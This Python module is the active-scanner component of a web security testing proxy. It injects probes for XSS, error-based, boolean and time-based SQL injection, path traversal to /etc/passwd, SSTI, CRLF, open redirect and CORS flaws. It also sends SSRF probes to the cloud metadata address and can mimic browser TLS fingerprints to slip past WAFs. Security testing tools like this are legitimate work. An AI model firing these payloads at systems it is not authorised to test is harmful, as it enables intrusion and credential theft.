"""
Active scanner  — small, high-signal probes for the requests you pick.

Philosophy (different from Burp's 100-check scanner):
  * You pick ONE request, we probe its parameters — a few dozen requests max,
    never a crawl. It stays readable and never runs away.
  * Every probe is non-destructive: unique markers, no DROP/DELETE payloads,
    no DoS patterns.
  * Findings stream to the UI live (same WebSocket as Intruder) and are saved
    into the Issues table, so passive + active findings end up in one report.

Probes (checked per injection point, capped at MAX_POINTS):
  xss        — marker reflected UNencoded → High; encoded → Info
  sqli       — quote probe triggering DB error signatures → High
  traversal  — /etc/passwd marker (root:x:0:0) in response → High
               (plain ../ chain AND ....// single-strip bypass form)
  ssti       — {{7*7}} renders to 49 → High
  openredir  — location-param redirecting off-site → Medium
  crlf       — injected header lands in the response → Medium
  reflect    — value echoed anywhere (recon hint) → Info

Whole-request probes:
  methods    — OPTIONS reveals risky verbs (PUT/DELETE/TRACE…) → Medium
  cors       — Origin echoed in Access-Control-Allow-Origin → Medium/High
  hosthdr    — attacker Host header reflected (poisoning prerequisite) → Medium
  listing    — autoindex / directory listing on the path → Medium

Only point this at systems you are authorised to test — it SENDS requests.
"""
import asyncio
import inspect
import re
import time
from urllib.parse import quote as _urlquote
from urllib.parse import urlsplit
from urllib.parse import urlsplit as _urlsplit

import httpx

SQL_ERRORS = re.compile(
    r"(you have an error in your sql syntax|SQL syntax.*?MySQL|warning: mysql_|"
    r"unclosed quotation mark|quoted string not properly terminated|"
    r"SQLite3?::|unterminated quoted string|ORA-\d{5}|PSQLException|"
    r"pg_query\(\)|Microsoft OLE DB Provider for SQL Server|"
    r"sqlite3\.\w+Error|psycopg2?\.\w+Error)", re.I)  # C1: python-style errors
XSS_MARK = "zxq9<svg/onload=alert(1)>q9zk"
XSS_MARK_PLAIN = "zxq9q9zk"
SQLI_MARK = "zq9'"
TRAV_MARK = "../../../../../../etc/passwd"
SSTI_MARK = "zq9{{7*7}}zk9"
CRLF_MARK = "zq9%0d%0aX-MyProxy-Probe: 1"
REDIR_PARAMS = {"redirect", "next", "url", "return", "goto", "returnurl",
                "redirect_uri", "continue", "dest", "r", "target", "forward",
                "to", "u", "out", "link"}  # C2: field-report misses

# C3: single-strip bypass form — a filter that removes ONE round of "../"
# turns each "....//" pair back into "../" (field-report CONFIRMED miss).
TRAV_BYPASS_MARK = "....//....//....//....//....//....//....//....//....//etc/passwd"

# injection points that make no sense to mutate (anti-tamper fields only —
# D2 correct (2026-11-19): the credential fields password|passwd|pwd|pass used to
# sit in this list too, which meant the boolean auth-bypass probe could never
# inject into them and the canonical AltoroMutual case (uid/pw login answering
# 302 + empty body) was undetectable — while the same endpoint fires instantly
# through a param named `login`. Credential params are now probed, but
# RESTRICTED to the sqli probes in run_scan below: no XSS/SSTI/CRLF/open-
# redirect payloads into auth fields (they only risk account lockouts), just
# the quote + boolean differential that the auth-bypass check needs.)
_SKIP_PARAM = re.compile(
    r"^(csrf|_csrf|xsrf|_token|token|auth|session)$", re.I)

_AUTH_PARAM = re.compile(
    r"^(password|passwd|pwd|pass|pw|userpass|password1|password2)$", re.I)

MAX_POINTS = 8
SEV_ORDER = {"High": 0, "Medium": 1, "Low": 2, "Info": 3}


def injection_points(method: str, path: str, body: str) -> list[tuple[str, str]]:
    """Return [(kind, name)] — 'query' or 'body' param names worth probing."""
    pts: list[tuple[str, str]] = []
    q = urlsplit(path).query
    if q:
        for pair in q.split("&"):
            name = pair.split("=", 1)[0]
            if name and not _SKIP_PARAM.match(name):
                pts.append(("query", name))
    if body and "=" in body and method.upper() in ("POST", "PUT", "PATCH"):
        ctype_hint = body[:1]
        for pair in body.split("&"):
            name = pair.split("=", 1)[0]
            if name and "=" in pair and not _SKIP_PARAM.match(name):
                pts.append(("body", name))
    return pts[:MAX_POINTS]


def _set_param(raw: str, kind: str, name: str, value: str) -> str:
    """Rewrite `name`'s value in the query string or form body of a raw request."""
    if kind == "query":
        def sub(m):
            return f"{name}={value}" if m.group(1) == name else m.group(0)
        raw = re.sub(r"([A-Za-z0-9_\-\[\]]+)=[^&\s]*", sub, raw, count=0)
        if f"{name}=" not in raw:
            # parameter not present — append to the path
            raw = re.sub(r"(\S+) HTTP/", rf"\1?{name}={value} HTTP/", raw, count=1)
        return raw
    # body form param
    def bsub(m):
        return f"{name}={value}" if m.group(1) == name else m.group(0)
    return re.sub(r"([A-Za-z0-9_\-\[\]]+)=[^&\n]*", bsub, raw, count=0)


PROBES = ["xss", "sqli", "traversal", "ssti", "openredir", "crlf", "reflect",
          "ssrf"]

#  field correct (2026-11-18): the sqli probe was error-based only — it injects
# a quote and looks for a DB error string in the body. An auth-bypass SQLi on a
# login that answers 302 + empty body (the canonical AltoroMutual case) emits no
# error, so it was missed entirely. These payloads drive a boolean-differential
# check: a logically-TRUE and a logically-FALSE injection that differ only in
# OR'1'='1 vs AND'1'='2. A non-injectable parameter treats both as the same
# opaque string and answers identically; an injectable one branches.
SQLI_BOOL = {
    "true":  "zzq' OR '1'='1'-- -",
    "false": "zzq' AND '1'='2'-- -",
    # two benign, equal-length, SQL-meta-free controls: if the endpoint already
    # answers these two differently it is non-deterministic and we must not flag
    "ctrl_a": "zzqBENIGNa1a",
    "ctrl_b": "zzqBENIGNb2b",
}


def _resp_sig(r) -> tuple:
    """Stable signature of a response: (status, redirect PATH, has-set-cookie,
    body length). Only the Location path is kept, so a volatile query string in
    a redirect does not look like a behaviour change."""
    loc = (r.headers.get("location", "") if r.headers else "") or ""
    try:
        loc = _urlsplit(loc).path or loc
    except Exception:
        pass
    return (r.status_code, loc, bool(r.headers.get("set-cookie") if r.headers else False),
            len(r.text or ""))


async def _sqli_boolean(send, raw: str, kind: str, name: str, scheme: str) -> dict | None:
    """Boolean / authentication-bypass SQLi via response differential.

    `send(method, url, headers, body)` must return an httpx-like response.
    Returns a High finding dict or None. Costs up to 4 requests; only called
    when the error-based check found nothing.
    """
    from .repeater import parse_raw

    async def shot(val: str):
        rr = _set_param(raw, kind, name, _urlquote(val, safe=""))
        m, u, h, b = parse_raw(rr, scheme)
        return await send(m, u, h, b)

    # 1) determinism guard: two distinct benign strings must look the same
    ca, cb = await shot(SQLI_BOOL["ctrl_a"]), await shot(SQLI_BOOL["ctrl_b"])
    sa, sb = _resp_sig(ca), _resp_sig(cb)
    if sa[0] != sb[0] or sa[1] != sb[1] or sa[2] != sb[2]:
        return None                       # noisy endpoint — can't trust a diff
    ctrl_len_delta = abs(sa[3] - sb[3])

    # 2) the actual true/false differential
    rt, rf = await shot(SQLI_BOOL["true"]), await shot(SQLI_BOOL["false"])
    st, sf = _resp_sig(rt), _resp_sig(rf)
    reasons = []
    if st[0] != sf[0]:
        reasons.append(f"HTTP status {sf[0]}→{st[0]}")
    if st[1] != sf[1]:
        reasons.append(f"redirect target {sf[1] or '—'} → {st[1] or '—'}")
    if st[2] != sf[2]:
        reasons.append("a cookie was set only for the true case" if st[2]
                       else "a cookie was set only for the false case")
    if abs(st[3] - sf[3]) > max(64, ctrl_len_delta * 4 + 64):
        reasons.append(f"body length differed by {abs(st[3] - sf[3])} bytes")
    if not reasons:
        return None
    return {"severity": "High", "probe": "sqli", "param": name,
            "title": "SQL injection (boolean / auth-bypass)",
            "detail": (f"Parameter '{name}': a logically-true injection "
                       f"(' OR '1'='1'-- -) and a logically-false one "
                       f"(' AND '1'='2'-- -) produced different responses — "
                       + "; ".join(reasons) + ". A non-injectable parameter "
                       "answers both identically, so this indicates the value "
                       "reaches a SQL query. Confirm by hand in Repeater.")}

# TIME-BASED blind SQLi — the boolean differential needs the
# page content to branch; endpoints that only differ in TIMING (logging the
# row, writing an audit record) stay invisible to it. Control-pair design:
#   * baseline  = two benign shots timed (median-ish, must agree)
#   * control   = a third benign shot — must NOT be slow (catches a server
#                 that is globally slow right now)
#   * payload   = engine-specific sleep, one at a time, first hit wins
# Thresholds are safe-by-default (2.5 s sleep ceiling, ~5 extra requests
# per param, at most 3 params per scan) and overridable by tests.
SQLI_TIME = [
    ("mysql",    "zzq' AND SLEEP({s})-- -"),
    ("postgres", "zzq' AND (SELECT pg_sleep({s})) IS NOT NULL-- -"),
    ("mssql",    "zzq' WAITFOR DELAY '0:0:{i}';-- -"),
]
TIME_SLEEP_S = 2.5
TIME_MIN_GAIN_S = 1.5
TIME_FACTOR = 2.0
TIME_CHECK_MAX = 3


async def _sqli_time(send, raw: str, kind: str, name: str, scheme: str,
                     budget: dict | None = None) -> dict | None:
    """Time-based blind SQLi via a control pair. Costs ≤5 requests.
    SQLite has no sleep primitive — an honest gap of this probe (documented
    in the finding text when it fires for another engine)."""
    from .repeater import parse_raw
    if budget is not None:
        if budget.get("time", 0) <= 0:
            return None
        budget["time"] -= 1

    async def timed(val: str):
        rr = _set_param(raw, kind, name, _urlquote(val, safe=""))
        m, u, h, b = parse_raw(rr, scheme)
        t0 = time.perf_counter()
        r = await send(m, u, h, b)
        return r, (time.perf_counter() - t0)

    # 1) baseline: two benign shots must agree (otherwise: noisy, skip)
    try:
        _, ta = await timed(SQLI_BOOL["ctrl_a"])
        _, tb = await timed(SQLI_BOOL["ctrl_b"])
    except Exception:
        return None
    base = min(ta, tb)                     # min = least-contaminated estimate
    if max(ta, tb) > base * 5 + 0.5:
        return None                        # baseline itself is unstable
    # 2) control: a DIFFERENT benign string must not be slow either
    try:
        _, tc = await timed(SQLI_BOOL["ctrl_a"] + "x")
        if tc - base >= max(TIME_MIN_GAIN_S, TIME_FACTOR * base):
            return None                    # server got slow mid-probe
    except Exception:
        return None
    # 3) payloads, one engine at a time, first hit wins
    for engine, tpl in SQLI_TIME:
        payload = tpl.format(s=TIME_SLEEP_S, i=max(1, int(TIME_SLEEP_S)))
        try:
            _, tp = await timed(payload)
        except Exception:
            continue
        if tp - base >= max(TIME_MIN_GAIN_S, TIME_FACTOR * base):
            return {"severity": "High", "probe": "sqli", "param": name,
                    "title": f"SQL injection (time-based blind, {engine})",
                    "detail": (f"Parameter '{name}': a benign value answers "
                               f"in {base * 1000:.0f} ms but a {engine} sleep "
                               f"payload ({TIME_SLEEP_S}s) answers in "
                               f"{tp:.1f} s — the value reaches a SQL query "
                               f"that executes engine functions. Timing "
                               f"threshold: >{max(TIME_MIN_GAIN_S, TIME_FACTOR * base):.1f}s "
                               f"over baseline. Confirm in Repeater "
                               f"(SQLite has no sleep — other engines only).")}
    return None

# whole-request probes — one request each per scan, independent of params
FLOW_PROBES = ["methods", "cors", "hosthdr", "listing"]
CORS_ORIGIN = "https://myproxy-cors.example"
HOSTHDR_MARK = "myproxy-host.example"


def _probe_value(probe: str, param: str) -> str:
    if probe == "xss":
        return XSS_MARK
    if probe == "sqli":
        return SQLI_MARK
    if probe == "traversal":
        return TRAV_MARK
    if probe == "ssti":
        return SSTI_MARK
    if probe == "openredir":
        return "https://myproxy-openredir.example/zq9"
    if probe == "crlf":
        return "zq9\r\nX-MyProxy-Probe: 1"
    return "zq9reflect9kz"


def _check(probe: str, param: str, resp_text: str, status: int, headers) -> dict | None:
    """Return a finding dict if the probe hit."""
    if probe == "xss":
        if XSS_MARK in resp_text:
            return {"severity": "High", "probe": probe, "param": param,
                    "title": "Reflected cross-site scripting (unencoded marker)",
                    "detail": f"Parameter '{param}' reflects HTML unencoded — the marker "
                              f"<svg/onload=...> came back verbatim. Confirm in a browser."}
        if XSS_MARK_PLAIN in resp_text and status == 200:
            return {"severity": "Info", "probe": probe, "param": param,
                    "title": "Parameter reflected (HTML-encoded)",
                    "detail": f"Parameter '{param}' is echoed but encoded — verify the "
                              f"encoding context (attribute/JS contexts still exploitable)."}
    elif probe == "sqli":
        m = SQL_ERRORS.search(resp_text)
        if m:
            return {"severity": "High", "probe": probe, "param": param,
                    "title": "SQL error on quote probe",
                    "detail": f"Parameter '{param}' with a single quote produced: "
                              f"{m.group(0)[:120]}"}
    elif probe == "traversal":
        if re.search(r"root:[x*!0a-z]*:0:0:", resp_text):
            return {"severity": "High", "probe": probe, "param": param,
                    "title": "Path traversal — /etc/passwd readable",
                    "detail": f"Parameter '{param}' with a traversal sequence returned "
                              f"a passwd entry (root:x:0:0)."}
    elif probe == "ssti":
        if "zq949zk9" in resp_text or "zq949" in resp_text:
            return {"severity": "High", "probe": probe, "param": param,
                    "title": "Server-side template injection ({{7*7}} → 49)",
                    "detail": f"Parameter '{param}' evaluated the template expression."}
    elif probe == "openredir":
        loc = headers.get("location", "") if headers else ""
        if param.lower() in REDIR_PARAMS and status in (301, 302, 303, 307, 308)\
                and "myproxy-openredir.example" in loc:
            return {"severity": "Medium", "probe": probe, "param": param,
                    "title": "Open redirect",
                    "detail": f"Parameter '{param}' redirected to an external host: {loc[:120]}"}
    elif probe == "crlf":
        if headers and headers.get("x-myproxy-probe") == "1":
            return {"severity": "Medium", "probe": probe, "param": param,
                    "title": "CRLF / header injection",
                    "detail": f"Parameter '{param}' injected a custom header into the "
                              f"response (X-MyProxy-Probe: 1)."}
    elif probe == "reflect":
        if "zq9reflect9kz" in resp_text:
            return {"severity": "Info", "probe": probe, "param": param,
                    "title": "Parameter reflected in response",
                    "detail": f"Parameter '{param}' value is echoed — candidates for "
                              f"XSS/SSI/context testing."}
    return None


# ------------------------------------------------- whole-request probes
def _check_methods(status: int, headers) -> dict | None:
    """OPTIONS response reveals dangerous verbs in Allow/Public."""
    if status not in (200, 204) or not headers:
        return None
    allow = f"{headers.get('allow', '')} {headers.get('public', '')}"
    verbs = {v.strip().upper() for v in allow.replace(",", " ").split() if v.strip()}
    risky = sorted(verbs & {"PUT", "DELETE", "TRACE", "PATCH", "COPY", "MOVE"})
    if risky:
        return {"severity": "Medium", "probe": "methods", "param": "(request)",
                "title": "Risky HTTP methods allowed",
                "detail": "OPTIONS advertises: " + ", ".join(risky) +
                          ". Verify each verb is actually usable and authorised."}
    return None


def _check_cors(status: int, headers) -> dict | None:
    """Arbitrary Origin reflected in Access-Control-Allow-Origin."""
    if not headers:
        return None
    acao = (headers.get("access-control-allow-origin") or "").strip()
    acac = (headers.get("access-control-allow-credentials") or "").strip().lower()
    if acao == CORS_ORIGIN:
        sev = "High" if acac == "true" else "Medium"
        return {"severity": sev, "probe": "cors", "param": "(request)",
                "title": "CORS reflects arbitrary Origin" +
                         (" (with credentials)" if acac == "true" else ""),
                "detail": f"Access-Control-Allow-Origin echoes back any origin "
                          f"({acao})." + (" Allow-Credentials is true — any site can "
                          "read authenticated responses." if acac == "true" else "")}
    if acao == "*" and acac == "true":
        #  field review: browsers (not frameworks) enforce CORS, and every
        # browser refuses credentialed reads when the allowed origin is "*".
        return {"severity": "Low", "probe": "cors", "param": "(request)",
                "title": "CORS wildcard with credentials",
                "detail": "Access-Control-Allow-Origin: * with Allow-Credentials: "
                          "true. Browsers refuse credentialed reads for a wildcard, "
                          "so this is not exploitable from a browser by itself; it "
                          "is a misconfiguration worth resolving. The arbitrary-Origin "
                          "reflection result above is the real CORS test."}
    if acao == "*":
        return {"severity": "Low", "probe": "cors", "param": "(request)",
                "title": "CORS wildcard origin",
                "detail": "Any site may read this response without credentials. "
                          "Fine for public APIs, risky if the body is user-specific."}
    return None


def _check_hosthdr(resp_text: str, status: int, headers) -> dict | None:
    """Attacker-controlled Host reflected → cache/reset poisoning hint."""
    loc = (headers.get("location", "") if headers else "")
    if HOSTHDR_MARK in loc:
        return {"severity": "Medium", "probe": "hosthdr", "param": "(request)",
                "title": "Host header reflected in Location",
                "detail": "A forged Host header came back in the Location header — "
                          "classic prerequisite for password-reset poisoning and "
                          "web-cache poisoning. Check where the app builds URLs."}
    if status == 200 and HOSTHDR_MARK in resp_text:
        return {"severity": "Medium", "probe": "hosthdr", "param": "(request)",
                "title": "Host header reflected in body",
                "detail": "A forged Host header came back in the response body — "
                          "classic prerequisite for password-reset poisoning and "
                          "web-cache poisoning. Check where the app builds URLs."}
    return None


def _check_listing(resp_text: str, status: int) -> dict | None:
    """Autoindex / directory listing on the request path."""
    if status == 200 and ("Index of /" in resp_text
                          or "Directory listing for" in resp_text):
        return {"severity": "Medium", "probe": "listing", "param": "(request)",
                "title": "Directory listing enabled",
                "detail": "The path returns an autoindex page — attackers can "
                          "enumerate files that were meant to stay hidden."}
    return None


def _impersonated_client(impersonate: str):
    """httpx.AsyncClient-shaped wrapper over curl_cffi — the scanner's probes
    (and the whole-request checks) call c.request(...) and read .status_code /
    .headers / .text, which curl_cffi responses already provide."""
    from curl_cffi.requests import AsyncSession

    class _Client:
        def __init__(self):
            self._s = AsyncSession(impersonate=impersonate, verify=False,
                                   timeout=20, allow_redirects=False)

        async def request(self, method, url, headers=None, content=None):
            return await self._s.request(method, url, headers=dict(headers or {}),
                                         data=content)

        async def __aenter__(self):
            return self

        async def __aexit__(self, *exc):
            try:
                await self._s.close()
            except Exception:
                pass
            return False

    return _Client()


async def _flow_probe(c: "httpx.AsyncClient", probe: str, method: str, url: str,
                      headers: dict, body: str) -> dict | None:
    """Send the ONE request a whole-request probe needs and judge it."""
    try:
        if probe == "methods":
            r = await c.request("OPTIONS", url, headers=dict(headers))
            return _check_methods(r.status_code, r.headers)
        if probe == "cors":
            h = dict(headers)
            h["Origin"] = CORS_ORIGIN
            r = await c.request("GET", url, headers=h,
                                content=body.encode() if body else None)
            return _check_cors(r.status_code, r.headers)
        if probe == "hosthdr":
            h = dict(headers)
            h["Host"] = HOSTHDR_MARK
            r = await c.request(method if method != "HEAD" else "GET", url,
                                headers=h,
                                content=body.encode() if body else None)
            return _check_hosthdr(r.text, r.status_code, r.headers)
        if probe == "listing":
            parts = urlsplit(url)
            path = parts.path or "/"
            if not path.endswith("/"):
                path += "/"
            r = await c.request("GET", f"{parts.scheme}://{parts.netloc}{path}",
                                headers=dict(headers))
            return _check_listing(r.text, r.status_code)
    except Exception:
        return None
    return None


# ------------------------------------------------------------- SSRF
# The OOB listener existed, manual mints existed, correlation existed —
# only the ACTIVE probe was missing. For URL-shaped parameters we plant a
# per-parameter OOB token as the parameter's value; if the target makes the
# second connection, the token comes back in db.oob_hits and the finding
# carries the parameter's name. A cloud-metadata probe rides along.
SSRF_PARAM = re.compile(
    r"^(url|uri|href|src|source|dest|destination|target|site|server|host|"
    r"fetch|load|open|read|file|path|doc|document|remote|callback|webhook|"
    r"feed|rss|proxy|image|img|media|download|report|share|preview|tpl|"
    r"template|page|include|view|render|check|ping|validate)$", re.I)
SSRF_URLISH = re.compile(r"^(https?://|//|www\.)", re.I)
SSRF_META = "http://169.254.169.254/latest/meta-data/"
SSRF_WAIT_S = 5.0
SSRF_MAX_PARAMS = 4


def _param_value(raw: str, kind: str, name: str) -> str:
    m = re.search(
        (r"([?&])" if kind == "query" else r"([?&\n])") +
        re.escape(name) + r"=([^&\s\n]*)", raw)
    if not m:
        return ""
    from urllib.parse import unquote
    return unquote(m.group(2))


async def _ssrf_phase(send, raw: str, scheme: str,
                      pts: list[tuple[str, str]],
                      on_result=None, wait_s: float | None = None,
                      hits: list | None = None) -> list:
    """Plant OOB tokens in URL-shaped parameters, fire, wait, correlate.

    `hits` (unit-test seam): pre-recorded hit rows to correlate against —
    skips the listener wait entirely. `wait_s` overrides the default
    callback wait."""
    from . import db as _db
    from .repeater import parse_raw

    candidates = []
    for kind, name in pts:
        if name.startswith("("):
            continue
        val = _param_value(raw, kind, name)
        if SSRF_PARAM.match(name) or SSRF_URLISH.match(val):
            candidates.append((kind, name))
        if len(candidates) >= SSRF_MAX_PARAMS:
            break
    if not candidates:
        return []
    try:
        from . import oob as _oob
        oob_up = _oob.status()["running"]
    except Exception:
        oob_up = False
    tokens: dict[str, tuple[str, str]] = {}      # token -> (kind, name)
    findings: list = []
    for kind, name in candidates:
        payloads: list[str] = []
        if oob_up:
            try:
                tok = _oob.new_token(origin={
                    "kind": "scan", "label": f"ssrf:{name}",
                    "auto_issue": False})       # we correlate + issue here
                tokens[tok["token"]] = (kind, name)
                payloads.append(tok["url"])
            except Exception:
                oob_up = False
        payloads.append(SSRF_META)              # cloud metadata probe
        for pv in payloads:
            try:
                m2, u2, h2, b2 = parse_raw(
                    _set_param(raw, kind, name, _urlquote(pv, safe="")),
                    scheme)
                r = await send(m2, u2, h2, b2)
                if pv == SSRF_META and r is not None:
                    text = (getattr(r, "text", "") or "")
                    if r.status_code == 200 and any(
                            m in text for m in ("ami-id", "instance-id",
                                                "availability-zone")):
                        f = {"severity": "Critical", "probe": "ssrf",
                             "param": name,
                             "title": "SSRF to cloud metadata (169.254.169.254)",
                             "detail": (f"Parameter '{name}' pointing at the "
                                        f"cloud metadata endpoint returned "
                                        f"instance metadata — the target "
                                        f"fetches attacker-supplied URLs AND "
                                        f"its metadata service is reachable "
                                        f"from it (credential-theft class).")}
                        findings.append(f)
                        if on_result:
                            res = on_result(f)
                            if asyncio.iscoroutine(res):
                                await res
            except Exception:
                pass
    if oob_up and tokens:
        await asyncio.sleep(SSRF_WAIT_S if wait_s is None else wait_s)
        try:
            hits_now = _db.oob_hits(limit=300) if hits is None else hits
        except Exception:
            hits_now = []
        seen_tokens = {h.get("token") for h in hits_now}
        for tok, (kind, name) in tokens.items():
            if tok in seen_tokens:
                f = {"severity": "High", "probe": "ssrf", "param": name,
                     "title": "SSRF (out-of-band callback received)",
                     "detail": (f"Parameter '{name}' was set to a unique "
                                f"myproxy OOB URL; the target made a SECOND "
                                f"connection to it — server-side request "
                                f"forgery confirmed on the wire. Hit recorded "
                                f"in the OOB tab. Blind classes (internal "
                                f"hosts, cloud metadata) may exist even "
                                f"without callbacks.")}
                findings.append(f)
                if on_result:
                    res = on_result(f)
                    if asyncio.iscoroutine(res):
                        await res
    # response-visible metadata hit (works without the OOB listener)
    return findings


async def run_scan(raw: str, scheme: str = "https", probes: list[str] | None = None,
                   concurrency: int = 4, delay: float = 0.15,
                   on_result=None, cancel: asyncio.Event | None = None,
                   reauth=None, extra_cookies: dict | None = None,
                   impersonate: str | None = None) -> list:
    """Probe every injection point + run whole-request checks; return findings.

     session support:
      extra_cookies — dict applied to every probe request up front.
      reauth        — async callable (macro.ReauthProvider) invoked when a
                      probe gets a 401/403; it replays the login macro ONCE
                      (single-flight) and the probe retries with the fresh
                      jar. Authenticated scans stop dying at the first 401.
      impersonate   — send every probe through curl_cffi with a real
                      browser's TLS fingerprint ("chrome", "firefox", …).
                      WAFs that score clients by JA4 stop flagging the scan;
                      the probes are otherwise identical.
    """
    from .repeater import parse_raw
    from .macro import REAUTH_STATUSES, _merge_cookie_header

    def _get_cookie(hd: dict) -> str:
        for k, v in hd.items():
            if k.lower() == "cookie":
                return v
        return ""

    def _apply_jar(hd: dict, jar: dict | None) -> dict:
        if not jar:
            return hd
        hd = dict(hd)
        hd["Cookie"] = _merge_cookie_header(_get_cookie(hd), jar)
        return hd

    all_probes = PROBES + FLOW_PROBES
    probes = [p for p in (probes or all_probes) if p in all_probes]
    param_probes = [p for p in probes if p in PROBES]
    flow_probes = [p for p in probes if p in FLOW_PROBES]
    method, url, headers, body = parse_raw(raw, scheme)
    #  bug: this used urlsplit(url).path, which strips the QUERY STRING —
    # injection_points never saw the parameters, every point-probe degraded
    # to a synthetic "(path)" param appended after the existing query, and
    # scans of real parameterised URLs reported nothing but flow probes.
    pts = injection_points(method, url, body)
    if not pts and param_probes:               # single probe on the raw path anyway
        pts = [("query", "(path)")]
    sem = asyncio.Semaphore(max(1, concurrency))
    findings: list = []
    # F6: at most TIME_CHECK_MAX time-based checks per scan (each costs up
    # to 5 requests + sleeps) — bounded latency, first params win.
    budget = {"time": TIME_CHECK_MAX if "sqli" in param_probes else 0}
    client_kw = {"verify": False, "timeout": 20, "follow_redirects": False}
    # D2: credential fields only get the sqli probes (error-based + the
    # boolean auth-bypass differential) — see _AUTH_PARAM above
    jobs = [(kind, name, probe) for kind, name in pts for probe in param_probes
            if not _AUTH_PARAM.match(name) or probe == "sqli"]

    client_ctx = _impersonated_client(impersonate) if impersonate\
        else httpx.AsyncClient(**client_kw)
    async with client_ctx as c:
        async def _send(meth, u2, hh, b2):
            """Send with session support: extra cookies up front, macro
            replay + one retry when the app answers 401/403."""
            hh = _apply_jar(dict(hh or {}), extra_cookies)
            r = await c.request(meth, u2, headers=hh,
                                content=b2.encode() if b2 else None)
            if r.status_code in REAUTH_STATUSES and reauth is not None:
                jar = await reauth()          # single-flight inside the provider
                if jar:
                    r = await c.request(meth, u2, headers=_apply_jar(hh, jar),
                                        content=b2.encode() if b2 else None)
            return r

        async def one(kind, name, probe):
            if cancel is not None and cancel.is_set():
                return
            async with sem:
                if cancel is not None and cancel.is_set():
                    return
                probe_raw = _set_param(raw, kind, name, _probe_value(probe, name))
                try:
                    m2, u2, h2, b2 = parse_raw(probe_raw, scheme)
                    r = await _send(m2, u2, h2, b2)
                    f = _check(probe, name, r.text, r.status_code, r.headers)
                except Exception:
                    return
                if probe == "sqli" and f is None:           # boolean / auth-bypass
                    try:
                        f = await _sqli_boolean(_send, raw, kind, name, scheme)
                    except Exception:
                        f = None
                # time-based blind, control-pair design, budgeted
                if probe == "sqli" and f is None and not name.startswith("("):
                    try:
                        f = await _sqli_time(_send, raw, kind, name, scheme,
                                             budget)
                    except Exception:
                        f = None
                if probe == "traversal" and f is None:      # C3 bypass attempt
                    try:
                        raw3 = _set_param(raw, kind, name, TRAV_BYPASS_MARK)
                        m3, u3, h3, b3 = parse_raw(raw3, scheme)
                        r3 = await _send(m3, u3, h3, b3)
                        f = _check("traversal", name, r3.text, r3.status_code,
                                   r3.headers)
                        if f:
                            f["detail"] += (" The `....//` single-strip bypass "
                                            "form triggered it.")
                    except Exception:
                        pass
                if f:
                    findings.append(f)
                    if on_result:
                        try:
                            res = on_result(f)
                            if inspect.iscoroutine(res):
                                await res
                        except Exception:
                            pass
                await asyncio.sleep(delay)

        async def flow_one(probe):
            if cancel is not None and cancel.is_set():
                return
            async with sem:
                if cancel is not None and cancel.is_set():
                    return
                f = await _flow_probe(c, probe, method, url,
                                      _apply_jar(dict(headers), extra_cookies),
                                      body)
                if f:
                    findings.append(f)
                    if on_result:
                        try:
                            res = on_result(f)
                            if inspect.iscoroutine(res):
                                await res
                        except Exception:
                            pass
                await asyncio.sleep(delay)

        await asyncio.gather(*(one(*j) for j in jobs),
                             *(flow_one(p) for p in flow_probes))

        # active SSRF — OOB tokens planted in URL-shaped
        # parameters, cloud-metadata probe, callback correlation on the OOB
        # listener. INSIDE the client context: run_scan  ran the drop-in
        # phase AFTER `async with client_ctx` closed the shared httpx
        # client, so every request it sent raised RuntimeError and the
        # except-swallow turned the whole phase into a silent no-op (the
        # sensitive-files drop-in had the same latent bug since ).
        if "ssrf" in probes and (cancel is None or not cancel.is_set()):
            try:
                findings += await _ssrf_phase(_send, raw, scheme, pts,
                                              on_result=on_result)
            except Exception:
                pass

        # --- Drop-in active probes: async probe(raw, scheme, send)
        # hooks from checks/ run against the same request, sharing our
        # client config — same closed-client correct as above.
        if cancel is None or not cancel.is_set():
            from . import checks

            async def send(meth, u2, hdrs, b2):
                return await _send(meth, u2, hdrs, b2)

            try:
                findings += await checks.run_active_probes(raw, scheme, send)
            except Exception:
                pass

    findings.sort(key=lambda f: SEV_ORDER.get(f["severity"], 9))
    return findings
